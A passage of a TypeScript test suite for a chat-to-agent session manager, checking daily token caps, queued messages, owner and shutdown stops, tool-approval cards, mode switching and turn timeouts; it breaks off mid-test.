    play.tokensToday = cap;
    assert.equal(sayOf(play.send(opened), 'daily_cap').what.kept, 1);
    play.send(ended);
    assert.equal(play.stage, 'dormant');

    // The owner replies on the same day. The reply is taken, so it is kept: the word counts it
    // with the message that waited, and offers to continue with both. The owner is there, so
    // nobody is mentioned; the word is kept across a restart all the same, because the reply
    // has its receipt and nothing else would say that it waits.
    const replied = play.send(reply('m-2'));
    assert.deepEqual(replied, [
      {
        type: 'say',
        what: { kind: 'daily_cap', usedTokens: cap, capTokens: cap, kept: 2 },
        durable: true,
        mention: false,
      },
    ]);
    assert.deepEqual(waitingIds(play), ['m-1', 'm-2']);
    assert.equal(play.stage, 'dormant');

    // The next day the owner continues: both are handed over, in the order they came.
    play.tokensToday = 0;
    assert.equal(words(play.send(resume)), 'slot_request activity');
    play.send(granted);
    assert.deepEqual(sent(play.send(opened)), ['m-1', 'm-2']);
    assert.deepEqual(waitingIds(play), []);
    // Once: the turn ends, and a later continue sends what the button says and nothing again.
    play.play(announced, text('done'), completed);
    assert.deepEqual(sent(play.send(resume)), [`${MESSAGE_ID_PREFIX}-1`]);
    assert.deepEqual(sent(play.effects), ['m-1', 'm-2', `${MESSAGE_ID_PREFIX}-1`]);

    // A reply on the next day continues as the button does, and is handed over behind the others.
    const later = dormant();
    later.tokensToday = cap;
    later.play(begin(), reply('m-2'));
    assert.deepEqual(waitingIds(later), ['m-1', 'm-2']);
    later.tokensToday = 0;
    assert.equal(words(later.send(reply('m-3'))), 'slot_request activity');
    later.send(granted);
    assert.deepEqual(sent(later.send(opened)), ['m-1', 'm-2', 'm-3']);
    assert.deepEqual(sent(later.effects), ['m-1', 'm-2', 'm-3']);
  });

  it('opened on a day whose cap is used up closes the agent, and the messages stay behind', () => {
    const cap = LIMITS.dailyTokenCap;
    const play = opening();
    play.send(reply('m-2'));
    play.tokensToday = cap;
    const effects = play.send(opened);
    assert.equal(words(effects), 'say:daily_cap agent_close done:cancelled stop:tick');
    // Nobody asked just now, and the task may have been queued for long: the word names the
    // messages that wait, mentions the owner and is kept across a restart.
    assert.deepEqual(sayOf(effects, 'daily_cap'), {
      type: 'say',
      what: { kind: 'daily_cap', usedTokens: cap, capTokens: cap, kept: 2 },
      durable: true,
      mention: true,
    });
    assert.equal(play.stage, 'closing');
    assert.deepEqual(waitingIds(play), ['m-1', 'm-2']);
    assert.deepEqual(of(play.effects, 'agent_send'), []);

    // The agent has ended. Asking for a slot again would open it only to close it once more.
    const end = play.send(ended);
    assert.equal(words(end), 'stop:idle stop:turn stop:tick slot_release');
    assert.equal(play.stage, 'dormant');
    assert.deepEqual(waitingIds(play), ['m-1', 'm-2']);
    assert.equal(play.state.capped, undefined);

    // The owner is told again when trying again on the same day, and goes on the next.
    assert.equal(words(play.send(resume)), 'say:daily_cap');
    play.tokensToday = 0;
    assert.equal(words(play.send(resume)), 'slot_request activity');
    play.send(granted);
    assert.deepEqual(sent(play.send(opened)), ['m-1', 'm-2']);
  });

  it('the continue button after the cap of the day kept a queued task from starting', () => {
    const cap = LIMITS.dailyTokenCap;
    const play = opening();
    play.send(reply('m-2'));
    play.tokensToday = cap;
    const told = sayOf(play.send(opened), 'daily_cap').what;
    assert.equal(told.kept, 2);

    // Pressed on the same day, while the agent closes and when it has ended: the same word with
    // the same number and nothing else, for an owner who is there, and kept across a restart
    // because it names messages that wait. What waits is neither added to nor handed over.
    const again = [{ type: 'say', what: told, durable: true, mention: false }];
    assert.deepEqual(play.send(resume), again);
    play.send(ended);
    assert.deepEqual(play.send(resume), again);
    assert.deepEqual(play.send(resume), again);
    assert.equal(play.stage, 'dormant');
    assert.deepEqual(waitingIds(play), ['m-1', 'm-2']);

    // Pressed on a later day: the session asks for a slot, and a second press adds nothing.
    play.tokensToday = 0;
    assert.equal(words(play.send(resume)), 'slot_request activity');
    assert.deepEqual(play.send(resume), []);
    assert.deepEqual(waitingIds(play), ['m-1', 'm-2']);
    play.send(granted);
    assert.deepEqual(play.send(resume), []);
    // The messages that were kept are handed over in the order they came, and nothing else is.
    const handed = play.send(opened);
    assert.deepEqual(
      of(handed, 'agent_send').map((effect) => effect.message),
      [firstMessage('m-1'), message('m-2')],
    );
    assert.deepEqual(waitingIds(play), []);
    assert.equal(play.stage, 'running');

    // They are handed over once: a press during the turn does nothing, and one after it sends
    // what the button says, not the messages again.
    assert.deepEqual(play.send(resume), []);
    play.play(announced, text('done'), completed);
    assert.deepEqual(sent(play.send(resume)), [`${MESSAGE_ID_PREFIX}-1`]);
    assert.deepEqual(sent(play.effects), ['m-1', 'm-2', `${MESSAGE_ID_PREFIX}-1`]);
  });

  it('opened on a day whose cap is used up, with nothing waiting, leaves the agent idle', () => {
    const play = opening();
    play.send({ type: 'retract', messageId: 'm-1' });
    play.tokensToday = LIMITS.dailyTokenCap;
    // No turn would start, so the cap has nothing to refuse.
    const effects = play.send(opened);
    assert.equal(words(effects), 'agent_set_mode done:cancelled stop:tick start:idle');
    assert.equal(play.stage, 'idle');
    assert.equal(play.state.capped, undefined);
  });

  it('a message and a continue while the cap closes the agent', () => {
    const cap = LIMITS.dailyTokenCap;
    const told = (kept: number): Saying[] => [{ kind: 'daily_cap', usedTokens: cap, capTokens: cap, kept }];
    // The first message still waits when the agent has opened, and the word says so.
    const cappedNow = (): Play => {
      const play = opening();
      play.tokensToday = cap;
      play.send(opened);
      assert.equal(play.state.capped, true);
      return play;
    };

    // On that day what waits stays behind when the agent has ended. A message joins it all the
    // same, and the owner hears how many wait with it, as in a session at rest; a continue adds
    // nothing, and is told the same.
    const sameDay = cappedNow();
    assert.deepEqual(said(sameDay.send(resume)), told(1));
    assert.deepEqual(said(sameDay.send(reply('m-2'))), told(2));
    assert.deepEqual(said(sameDay.send(resume)), told(2));
    assert.deepEqual(waitingIds(sameDay), ['m-1', 'm-2']);
    assert.equal(sameDay.stage, 'closing');
    assert.equal(sameDay.state.capped, true);
    assert.equal(words(sameDay.send(ended)), 'stop:idle stop:turn stop:tick slot_release');
    assert.equal(sameDay.stage, 'dormant');
    assert.deepEqual(waitingIds(sameDay), ['m-1', 'm-2']);

    // The cap is no longer used up while the agent closes: the message waits like any other, and
    // the session goes on by itself.
    const nextDay = cappedNow();
    nextDay.tokensToday = 0;
    assert.deepEqual(nextDay.send(reply('m-2')), []);
    assert.equal(nextDay.state.capped, undefined);
    assert.deepEqual(waitingIds(nextDay), ['m-1', 'm-2']);
    assert.equal(
      words(nextDay.send(ended)),
      'stop:idle stop:turn stop:tick slot_release slot_request activity',
    );
    assert.equal(nextDay.stage, 'queued');

    // A continue then lets what waits continue, and adds nothing to it.
    const continued = cappedNow();
    continued.tokensToday = 0;
    assert.deepEqual(continued.send(resume), []);
    assert.deepEqual(waitingIds(continued), ['m-1']);
    assert.equal(
      words(continued.send(ended)),
      'stop:idle stop:turn stop:tick slot_release slot_request activity',
    );

    // Without either, what waited stays behind also when the cap is no longer used up: nothing
    // is opened again without the owner.
    const quiet = cappedNow();
    quiet.tokensToday = 0;
    assert.equal(words(quiet.send(ended)), 'stop:idle stop:turn stop:tick slot_release');
    assert.equal(quiet.stage, 'dormant');

    // All of this holds as well where the cap closes an agent that was idle when a message came.
    const idled = idle();
    idled.tokensToday = cap;
    idled.send(reply('m-2'));
    assert.equal(idled.state.capped, true);
    assert.deepEqual(said(idled.send(reply('m-3'))), told(2));
    idled.tokensToday = 0;
    assert.deepEqual(idled.send(reply('m-4')), []);
    assert.equal(idled.state.capped, undefined);
    assert.equal(
      words(idled.send(ended)),
      'stop:idle stop:turn stop:tick slot_release slot_request activity',
    );
    idled.send(granted);
    assert.deepEqual(sent(idled.send(opened)), ['m-2', 'm-3', 'm-4']);
  });

  it('a message and a continue for an agent that closes for another reason on a day whose cap is used up', () => {
    const cap = LIMITS.dailyTokenCap;
    // The ways an agent comes to close after which the session goes on by itself with what waits.
    const ways: [how: string, build: () => Play][] = [
      ['an eviction', closing],
      [
        'the idle timer',
        () => {
          const idled = idle();
          idled.pass(LIMITS.idleCloseMs);
          return played(idled, fire('idle'));
        },
      ],
      ['a start afresh', () => played(idle(), fresh)],
      ['a stop of the owner', stopping],
    ];
    // What the owner sends meanwhile, what waits for the next agent because of it, and how many
    // messages of the owner that is: the continue message is none.
    const sends: [what: string, input: SessionInput, waits: string[], kept: number][] = [
      ['a message', reply('m-2'), ['m-2'], 1],
      ['a continue', resume, [`${MESSAGE_ID_PREFIX}-1`], 0],
    ];
    for (const [how, build] of ways) {
      for (const [what, input, waits, kept] of sends) {
        const label: string = `${what} while ${how} closes the agent`;
        const play = build();
        // A continue goes on with a conversation. Where the owner dropped it, see below.
        if (input.type === 'resume' && play.state.record.agentSessionId === undefined) continue;
        play.tokensToday = cap;
        // The session is on its way to its next agent, as one that is queued: what the owner
        // sends only joins what waits for that agent, and nothing is said of the cap.
        assert.deepEqual(play.send(input), [], label);
        assert.deepEqual(waitingIds(play), waits, label);
        assert.equal(play.state.capped, undefined, label);
        // The agent has ended, and the session asks for a slot as on any other day.
        const end = play.send(ended);
        assert.equal(of(end, 'slot_request').length, 1, label);
        assert.equal(play.stage, 'queued', label);
        assert.equal(
          said(end).some((saying) => saying.kind === 'daily_cap'),
          false,
          label,
        );
        // The cap is looked at when the next agent has opened, where nobody asked just now. The
        // word counts the messages of the owner that wait, and is kept across a restart for them.
        play.send(granted);
        const effects = play.send(opened);
        assert.deepEqual(
          sayOf(effects, 'daily_cap'),
          {
            type: 'say',
            what: { kind: 'daily_cap', usedTokens: cap, capTokens: cap, kept },
            durable: kept > 0,
            mention: true,
          },
          label,
        );
        assert.deepEqual(sent(effects), [], label);
        play.send(ended);
        assert.equal(play.stage, 'dormant', label);
        assert.deepEqual(waitingIds(play), waits, label);
      }
    }

    // A continue while a start afresh closes the agent has nothing to continue: the owner dropped
    // the conversation, and nothing waits. It says so, on this day as on any other; no message of
    // the button waits for the next agent, and the session rests when this one has ended.
    const dropped = played(idle(), fresh);
    dropped.tokensToday = cap;
    assert.deepEqual(said(dropped.send(resume)), [{ kind: 'nothing_to_continue' }]);
    assert.deepEqual(waitingIds(dropped), []);
    assert.equal(words(dropped.send(ended)), 'stop:idle stop:turn stop:tick slot_release');
    assert.equal(dropped.stage, 'dormant');

    // When the cap is not used up by the time the next agent has opened, the turn starts.
    const lifted = closing();
    lifted.tokensToday = cap;
    lifted.play(reply('m-2'), ended, granted);
    lifted.tokensToday = 0;
    assert.deepEqual(sent(lifted.send(opened)), ['m-2']);
  });

  it('a stop of the owner takes back what waits in a session at rest, also what the cap of the day kept there, and says how many messages that was', () => {
    // The cap of the day kept a task from starting: it rests with its first message and a reply.
    const kept = dormant();
    kept.tokensToday = LIMITS.dailyTokenCap;
    kept.play(begin(), reply('m-2'));
    assert.deepEqual(waitingIds(kept), ['m-1', 'm-2']);
    // What waited is taken back with the stop, and the owner is told that, and how many: "nothing
    // is running" alone would pass over a whole task.
    assert.deepEqual(kept.send(stop('owner')), [
      { type: 'say', what: { kind: 'waiting_dropped', count: 2 }, durable: true, mention: false },
    ]);
    assert.deepEqual(waitingIds(kept), []);
    assert.equal(kept.stage, 'dormant');
    // A second stop finds nothing to take back, and says that nothing is running.
    assert.deepEqual(kept.send(stop('owner')), [
      { type: 'say', what: { kind: 'nothing_running' }, durable: false, mention: false },
    ]);
    // The task never reached an agent, and nothing of it waits any more: a continue on a later
    // day finds nothing to continue, and starts nothing.
    kept.tokensToday = 0;
    assert.deepEqual(kept.send(resume), [
      { type: 'say', what: { kind: 'nothing_to_continue' }, durable: false, mention: false },
    ]);
    assert.equal(kept.stage, 'dormant');
    assert.deepEqual(of(kept.effects, 'slot_request'), []);
    assert.deepEqual(sent(kept.effects), []);

    // So it is in a conversation that is lost.
    const lost = played(failed(), reply('m-2'));
    assert.deepEqual(waitingIds(lost), ['m-2']);
    assert.deepEqual(said(lost.send(stop('owner'))), [{ kind: 'waiting_dropped', count: 1 }]);
    assert.deepEqual(waitingIds(lost), []);
    assert.equal(lost.stage, 'failed');
    assert.deepEqual(said(lost.send(stop('owner'))), [{ kind: 'nothing_running' }]);

    // A shutdown takes nothing back: what waits at rest stays as it is, and nothing is said.
    const down = dormant();
    down.tokensToday = LIMITS.dailyTokenCap;
    down.play(begin(), reply('m-2'));
    assert.deepEqual(down.send(stop('shutdown')), []);
    assert.deepEqual(waitingIds(down), ['m-1', 'm-2']);
  });

  it('shutdown in every stage', () => {
    // What the shutdown says once the session has come to rest, and where the session is then.
    const rows: [Example, string, string[]][] = [
      ['dormant', 'dormant', []],
      ['failed', 'failed', []],
      ['queued', 'dormant', ['stopped shutdown 1']],
      ['opening', 'dormant', ['stopped shutdown 1']],
      ['running', 'dormant', ['stopped shutdown 0']],
      ['waiting', 'dormant', ['stopped shutdown 0']],
      // No turn was cut and nothing waits: there is nothing to tell in every idle thread.
      ['idle', 'dormant', []],
      ['closing', 'dormant', []],
      ['stopping', 'dormant', ['stopped shutdown 0']],
    ];
    for (const [example, stage, expected] of rows) {
      const play = EXAMPLES[example]();
      const from = play.steps.length;
      play.send(stop('shutdown'));
      if (play.state.agent === 'opening') play.send(opened);
      if (play.state.agent === 'closing') play.send(ended);
      const told = play.steps
        .slice(from)
        .flatMap((step) => of(step.effects, 'say'))
        .map((effect) => {
          assert.deepEqual([effect.durable, effect.mention], [true, true], example);
          const what = effect.what;
          // A shutdown takes nothing back, and here no turn had been handed a message meanwhile.
          if (what.kind === 'stopped') assert.deepEqual([what.dropped, what.unread], [0, 0], example);
          return what.kind === 'stopped' ? `stopped ${what.reason} ${what.undelivered}` : what.kind;
        });
      assert.deepEqual(told, expected, example);
      assert.equal(play.stage, stage, example);
      assert.equal(play.state.agent, 'none', example);
      assert.equal(play.state.slot, 'none', example);
      assert.equal(play.state.stopping, undefined, example);
      // Nothing is opened again without the owner, and nothing the owner sent is dropped.
      assert.deepEqual(
        play.steps.slice(from).flatMap((step) => of(step.effects, 'slot_request')),
        [],
        example,
      );
      assert.equal(
        play.state.record.waiting.length,
        example === 'queued' || example === 'opening' ? 1 : 0,
        example,
      );
    }
  });

  it('a shutdown replaces the reason of a stop that is under way, and the stop of the owner does not replace it back', () => {
    const play = stopping();
    play.send(reply('m-2'));
    assert.deepEqual(play.send(stop('shutdown')), []);
    assert.deepEqual(play.state.stopping, { reason: 'shutdown', cutTurn: true, dropped: 0 });
    assert.deepEqual(waitingIds(play), ['m-2']);
    assert.deepEqual(play.send(stop('timeout')), []);
    assert.deepEqual(play.state.stopping, { reason: 'shutdown', cutTurn: true, dropped: 0 });
    const effects = play.send(ended);
    assert.deepEqual(sayOf(effects, 'stopped').what, {
      kind: 'stopped',
      reason: 'shutdown',
      undelivered: 1,
      dropped: 0,
      unread: 0,
    });
    assert.equal(play.stage, 'dormant');

    // A shutdown is remembered also where nothing was being stopped: the agent was closing anyway.
    const evicted = closing();
    evicted.send(reply('m-2'));
    evicted.send(stop('shutdown'));
    assert.deepEqual(evicted.state.stopping, { reason: 'shutdown', cutTurn: false, dropped: 0 });
    assert.deepEqual(sayOf(evicted.send(ended), 'stopped').what, {
      kind: 'stopped',
      reason: 'shutdown',
      undelivered: 1,
      dropped: 0,
      unread: 0,
    });
    assert.equal(evicted.stage, 'dormant');
  });

  it('a stop of the owner while the agent closes for another reason', () => {
    // The agent of an idle session is being closed, and a reply waits for the agent that follows.
    const play = closing();
    play.send(reply('m-2'));
    assert.deepEqual(play.send(stop('owner')), []);
    // Nothing is done to the agent, which is closing already. The stop is remembered all the
    // same, with the reply it took back.
    assert.deepEqual(play.state.stopping, { reason: 'owner', cutTurn: false, dropped: 1 });
    assert.deepEqual(waitingIds(play), []);
    const effects = play.send(ended);
    // The owner took the reply back with the stop, and hears that the stop was carried out and
    // what went with it.
    assert.equal(words(effects), 'stop:idle stop:turn stop:tick say:stopped slot_release');
    assert.deepEqual(sayOf(effects, 'stopped'), {
      type: 'say',
      what: { kind: 'stopped', reason: 'owner', undelivered: 0, dropped: 1, unread: 0 },
      durable: true,
      mention: false,
    });
    assert.equal(play.stage, 'dormant');
    assert.equal(play.state.stopping, undefined);

    // However the agent came to close, the owner is answered once it has ended.
    const ways: [how: string, build: () => Play, answer: Saying['kind']][] = [
      ['an eviction', closing, 'stopped'],
      [
        'the idle timer',
        () => {
          const idled = idle();
          idled.pass(LIMITS.idleCloseMs);
          return played(idled, fire('idle'));
        },
        'stopped',
      ],
      // The conversation was forgotten, and no agent knows of what comes next: nothing is left
      // that continuing could go on with.
      ['a start afresh', () => played(idle(), fresh), 'cancelled_before_start'],
      // The task had not begun when the cap of the day closed its agent.
      [
        'the cap of the day',
        () => {
          const capped = opening();
          capped.tokensToday = LIMITS.dailyTokenCap;
          return played(capped, opened);
        },
        'cancelled_before_start',
      ],
      // The death is what ended the agent, and it is what the owner hears of.
      ['the death of the agent', () => played(running(), fatal(true)), 'agent_died'],
    ];
    for (const [how, build, answer] of ways) {
      const closingNow = build();
      assert.equal(closingNow.stage, 'closing', how);
      assert.equal(closingNow.state.stopping, undefined, how);
      const waited = closingNow.state.record.waiting.length;
      assert.deepEqual(closingNow.send(stop('owner')), [], how);
      assert.deepEqual(closingNow.state.stopping, { reason: 'owner', cutTurn: false, dropped: waited }, how);
      assert.deepEqual(waitingIds(closingNow), [], how);
      assert.deepEqual(
        of(closingNow.send(ended), 'say').map((effect) => effect.what.kind),
        [answer],
        how,
      );
      assert.equal(closingNow.stage, 'dormant', how);
    }

    // A reason only a timer gives is not remembered there: no turn is left to run out of time.
    for (const reason of ['timeout', 'approval_expired'] as const) {
      const timed = closing();
      timed.send(reply('m-2'));
      assert.deepEqual(timed.send(stop(reason)), [], reason);
      assert.equal(timed.state.stopping, undefined, reason);
      assert.equal(
        words(timed.send(ended)),
        'stop:idle stop:turn stop:tick slot_release slot_request activity',
        reason,
      );
    }
  });

  it('a stop of the owner while a stop for another reason is under way', () => {
    // The turn ran out of time and is being stopped: the owner's stop adds nothing, and the reason stays.
    const timed = running();
    timed.pass(LIMITS.turnTimeoutMs);
    timed.send(fire('turn'));
    assert.deepEqual(timed.state.stopping, { reason: 'timeout', cutTurn: true, dropped: 0 });
    assert.deepEqual(timed.send(stop('owner')), []);
    assert.deepEqual(timed.state.stopping, { reason: 'timeout', cutTurn: true, dropped: 0 });
    assert.deepEqual(said(timed.send(ended)), [
      { kind: 'stopped', reason: 'timeout', undelivered: 0, dropped: 0, unread: 0 },
    ]);

    // A shutdown that found the agent closing is not replaced either. The owner still takes back what waits.
    const down = closing();
    down.play(reply('m-2'), stop('shutdown'));
    assert.deepEqual(down.send(stop('owner')), []);
    assert.deepEqual(down.state.stopping, { reason: 'shutdown', cutTurn: false, dropped: 1 });
    assert.deepEqual(waitingIds(down), []);
    // No turn was cut and nothing waits any more, but the owner took a reply back: the shutdown
    // says so, and the stop of the owner has its answer.
    assert.deepEqual(said(down.send(ended)), [
      { kind: 'stopped', reason: 'shutdown', undelivered: 0, dropped: 1, unread: 0 },
    ]);
    assert.equal(down.stage, 'dormant');
  });

  it('a second stop while the agent opens', () => {
    // The reason that is remembered gives way only to a shutdown and to a thread that is gone.
    const rows: [first: StopReason, second: StopReason, remembered: StopReason][] = [
      ['owner', 'owner', 'owner'],
      ['owner', 'timeout', 'owner'],
      ['owner', 'shutdown', 'shutdown'],
      ['owner', 'thread_gone', 'thread_gone'],
      ['shutdown', 'owner', 'shutdown'],
      ['shutdown', 'approval_expired', 'shutdown'],
      ['shutdown', 'shutdown', 'shutdown'],
      ['shutdown', 'thread_gone', 'thread_gone'],
      ['thread_gone', 'owner', 'thread_gone'],
      ['thread_gone', 'shutdown', 'thread_gone'],
    ];
    for (const [first, second, remembered] of rows) {
      const play = opening();
      play.play(stop(first), stop(second));
      // The first message waited: the first stop of the owner took it back, whatever came before or after.
      const dropped = first === 'owner' || (first === 'shutdown' && second === 'owner') ? 1 : 0;
      assert.deepEqual(
        play.state.stopping,
        { reason: remembered, cutTurn: false, dropped },
        `${first}, then ${second}`,
      );
      assert.equal(play.stage, 'opening');
    }

    // The owner stops, then the bridge shuts down: what the owner took back stays taken back.
    // The shutdown cut no turn and leaves nothing waiting, and says all the same that it stopped
    // the task, with the message the owner took back: that is the answer to the owner's stop.
    const taken: Saying = { kind: 'stopped', reason: 'shutdown', undelivered: 0, dropped: 1, unread: 0 };
    const overtaken = opening();
    overtaken.play(stop('owner'), stop('shutdown'));
    assert.deepEqual(waitingIds(overtaken), []);
    assert.equal(words(overtaken.send(opened)), 'agent_close done:interrupted stop:tick');
    const end = overtaken.send(ended);
    assert.equal(words(end), 'stop:idle stop:turn stop:tick say:stopped slot_release');
    assert.deepEqual(said(end), [taken]);
    assert.equal(overtaken.stage, 'dormant');

    // The other way round the owner's stop still takes back what waits, and is answered the same.
    const down = opening();
    down.play(stop('shutdown'), stop('owner'));
    assert.deepEqual(waitingIds(down), []);
    const refused = down.send({ type: 'open_failed', message: 'no such binary' });
    assert.equal(words(refused), 'done:interrupted stop:tick slot_release say:stopped');
    assert.deepEqual(said(refused), [taken]);
    assert.equal(down.stage, 'dormant');
  });

  it('a stop after the agent died', () => {
    // The agent dies during a turn, and the bridge shuts down before the agent has ended. The
    // shutdown cut no turn and nothing waits, so it alone would say nothing: the death is told.
    const down = running();
    down.play(fatal(true), stop('shutdown'));
    assert.deepEqual(down.state.died, { message: 'the process exited', lost: false });
    assert.deepEqual(down.state.stopping, { reason: 'shutdown', cutTurn: false, dropped: 0 });
    assert.deepEqual(of(down.send(ended), 'say'), [
      { type: 'say', what: diedOf('the process exited'), durable: true, mention: true },
    ]);
    assert.equal(down.stage, 'dormant');

    // With a reply waiting, the death names it, and the shutdown does not say it a second time.
    const waits = running();
    waits.play(fatal(true), reply('m-2'), stop('shutdown'));
    assert.deepEqual(said(waits.send(ended)), [{ ...diedOf('the process exited'), undelivered: 1 }]);
    assert.deepEqual(waitingIds(waits), ['m-2']);
    assert.equal(waits.stage, 'dormant');

    // A conversation that is lost stays lost, whatever stop follows.
    const lost = running();
    lost.play(fatal(false, 'the transcript is gone'), stop('shutdown'));
    assert.deepEqual(said(lost.send(ended)), [{ ...diedOf('the transcript is gone'), lost: true }]);
    assert.equal(lost.stage, 'failed');

    // In a thread that is gone nobody is there to be told, and nothing stays behind.
    const gone = running();
    gone.play(fatal(true), reply('m-2'), threadGone);
    assert.deepEqual(said(gone.send(ended)), []);
    assert.deepEqual(waitingIds(gone), []);
    assert.equal(gone.stage, 'dormant');
  });

  it('a stop of the owner after the agent died', () => {
    // The agent dies during a turn. Two replies arrive before the agent has ended, and wait; then
    // the owner stops. Nothing is done to the agent, which is going already, and the stop takes
    // the replies back.
    const play = running();
    play.play(fatal(true), reply('m-2'), reply('m-3'));
    assert.deepEqual(play.send(stop('owner')), []);
    assert.deepEqual(play.state.stopping, { reason: 'owner', cutTurn: false, dropped: 2 });
    assert.deepEqual(waitingIds(play), []);
    // The death is what ended the agent, and it is the one word that is said: it names what the
    // stop took back, so that no reply the owner has a receipt for goes without a word.
    const effects = play.send(ended);
    assert.equal(words(effects), 'stop:idle stop:turn stop:tick say:agent_died slot_release');
    assert.deepEqual(sayOf(effects, 'agent_died'), {
      type: 'say',
      what: { ...diedOf('the process exited'), dropped: 2 },
      durable: true,
      mention: true,
    });
    assert.equal(play.stage, 'dormant');
    assert.equal(play.state.stopping, undefined);

    // Counted over every stop of the owner until the agent has ended, beside the reply that
    // arrives behind the last of them and stays.
    const twice = running();
    twice.play(fatal(true), reply('m-2'), stop('owner'), reply('m-3'), reply('m-4'), stop('owner'));
    twice.send(reply('m-5'));
    assert.deepEqual(said(twice.send(ended)), [
      { ...diedOf('the process exited'), undelivered: 1, dropped: 3 },
    ]);
    assert.deepEqual(waitingIds(twice), ['m-5']);

    // Beside the messages the agent may not have read: the turn had been handed one while it ran.
    const handed = handedTurn(1);
    handed.play(fatal(true), reply('m-2'), stop('owner'));
    assert.deepEqual(said(handed.send(ended)), [{ ...diedOf('the process exited'), unread: 1, dropped: 1 }]);

    // A shutdown that overtakes the stop of the owner leaves what the owner took back taken back,
    // and the death names it all the same.
    const down = running();
    down.play(fatal(true), reply('m-2'), stop('owner'), stop('shutdown'));
    assert.deepEqual(down.state.stopping, { reason: 'shutdown', cutTurn: false, dropped: 1 });
    assert.deepEqual(said(down.send(ended)), [{ ...diedOf('the process exited'), dropped: 1 }]);

    // So it is where the conversation is lost.
    const lost = running();
    lost.play(fatal(false, 'the transcript is gone'), reply('m-2'), stop('owner'));
    assert.deepEqual(said(lost.send(ended)), [
      { ...diedOf('the transcript is gone'), lost: true, dropped: 1 },
    ]);
    assert.equal(lost.stage, 'failed');

    // A stop that takes nothing back adds nothing to the word: one of the owner that finds
    // nothing waiting, and a shutdown, which leaves what waits where it is.
    const empty = running();
    empty.play(fatal(true), stop('owner'));
    assert.deepEqual(said(empty.send(ended)), [diedOf('the process exited')]);
    const kept = running();
    kept.play(fatal(true), reply('m-2'), stop('shutdown'));
    assert.deepEqual(said(kept.send(ended)), [{ ...diedOf('the process exited'), undelivered: 1 }]);

    // In a thread that is gone nothing is said of what the owner had taken back either.
    const gone = running();
    gone.play(fatal(true), reply('m-2'), stop('owner'), threadGone);
    assert.deepEqual(said(gone.send(ended)), []);
  });

  it('thread_gone in every stage', () => {
    const gone: SessionInput[] = [threadGone, stop('thread_gone')];
    for (const example of EXAMPLE_NAMES) {
      for (const input of gone) {
        // A message waits wherever the stage lets one wait.
        const play =
          example === 'dormant' ? new Play(recordOf({ waiting: [message('m-0')] })) : EXAMPLES[example]();
        if (['queued', 'opening', 'closing', 'failed'].includes(play.stage)) play.send(reply('m-2'));
        assert.equal(
          play.state.record.waiting.length > 0,
          !['running', 'waiting', 'idle'].includes(example),
          example,
        );
        const from = play.steps.length;
        play.send(input);
        // Whatever arrives afterwards, the session comes to rest without a word.
        if (play.state.agent === 'opening') play.send(opened);
        if (play.state.agent === 'closing') play.play(reply('m-3'), stop('shutdown'), ended);
        const after = play.steps.slice(from).flatMap((step) => step.effects);
        const label: string = `${example}, ${input.type}`;
        assert.deepEqual(
          of(after, 'say').map((effect) => effect.what.kind),
          [],
          label,
        );
        assert.deepEqual(of(after, 'slot_request'), [], label);
        assert.equal(play.stage, example === 'failed' ? 'failed' : 'dormant', label);
        assert.deepEqual(waitingIds(play), [], label);
        assert.equal(play.state.agent, 'none', label);
        assert.equal(play.state.stopping, undefined, label);
      }
    }
  });

  it('thread_gone forgets the outcomes that were kept for cards on their way', () => {
    const gone: SessionInput[] = [threadGone, stop('thread_gone')];
    for (const input of gone) {
      const play = running();
      // One approval was decided before its card arrived, and one is still open without a card.
      play.send(ask(requestOf('Bash')));
      play.send(reply('m-2'));
      play.send(ask(requestOf('Edit')));
      assert.equal(play.state.decidedEarly.length, 1);
      assert.equal(words(play.send(input)), 'decide:cancelled:unposted agent_stop stop:turn activity');
      assert.deepEqual(play.state.decidedEarly, []);
      // A card that arrives all the same is left as it is: there is nowhere to replace it.
      assert.deepEqual(play.send(posted('apr-1')), []);
    }
  });

  it('a machine without automatic mode with a record that says auto', () => {
    const play = opening({ record: { mode: 'auto' }, autoAvailable: false });
    // The agent is told the mode requests are judged under, not the one the record names.
    assert.deepEqual(of(play.send(opened), 'agent_set_mode'), [{ type: 'agent_set_mode', mode: 'ask' }]);

    // What automatic mode would allow is asked, and the card does not offer the switch to it.
    const effects = play.send(ask(requestOf('Bash')));
    assert.equal(words(effects), 'put:pending say:approval stop:turn activity');
    assert.deepEqual(openApproval(play).record.offers, ['approve', 'deny']);
    assert.deepEqual(play.send(click(approvalId(play), 'approve_auto')), []);

    // Automatic mode is refused, and an approval is judged under ask.
    assert.deepEqual(said(play.send(setMode('auto', true))), [{ kind: 'auto_unavailable' }]);
    assert.deepEqual(said(play.send(setMode('auto', false))), [{ kind: 'auto_unavailable' }]);
    assert.equal(openApproval(play).record.state, 'pending');
    play.send(click(approvalId(play), 'approve'));
    assert.deepEqual(
      play.judged.map((judgement) => judgement.mode),
      ['ask', 'ask'],
    );

    // The record can still be switched to the mode the machine has.
    assert.equal(
      words(play.send(setMode('ask', true))),
      'agent_set_mode redraw_control activity say:mode_changed',
    );
    assert.equal(play.state.record.mode, 'ask');
  });
});

// ----------------------------------------------------------------------------- timers that fire by themselves

describe('a session whose timers fire when they are due', { timeout: 60_000 }, () => {
  it('stops a turn that has worked for the limit, and tells the owner why', () => {
    const play = running({ timing: 'fire' });
    play.pass(LIMITS.turnTimeoutMs - 1);
    assert.equal(play.stage, 'running');
    const effects = play.pass(1);
    assert.equal(words(effects), 'agent_stop stop:turn activity');
    assert.equal(play.stage, 'closing');
    play.send(turnEnd('interrupted'));
    assert.deepEqual(sayOf(play.send(ended), 'stopped'), {
      type: 'say',
      what: { kind: 'stopped', reason: 'timeout', undelivered: 0, dropped: 0, unread: 0 },
      durable: true,
      mention: true,
    });
    assert.equal(play.stage, 'dormant');
    assert.deepEqual([...play.timers.keys()], []);
  });

  it('redraws the activity message every tick while the turn runs, and not while it waits for the owner', () => {
    const play = running({ timing: 'fire' });
    const ticks = play.pass(4 * TICK_MS);
    assert.equal(
      words(ticks),
      'activity start:tick activity start:tick activity start:tick activity start:tick',
    );

    play.send(ask(requestOf('Bash')));
    play.send(posted(approvalId(play)));
    assert.deepEqual(of(play.pass(5 * MINUTE), 'activity'), []);

    // Once the owner has decided, the message says so at once and the ticks go on.
    const decided = play.send(click(approvalId(play), 'approve'));
    assert.equal(words(decided), 'decide:approved start:turn activity start:tick');
    assert.equal(words(play.pass(2 * TICK_MS)), 'activity start:tick activity start:tick');
  });

  it('does not count the wait for the owner against the limit of the turn', () => {
    const play = running({ timing: 'fire' });
    play.pass(40 * MINUTE);
    play.send(ask(requestOf('Bash')));
    play.send(posted(approvalId(play)));
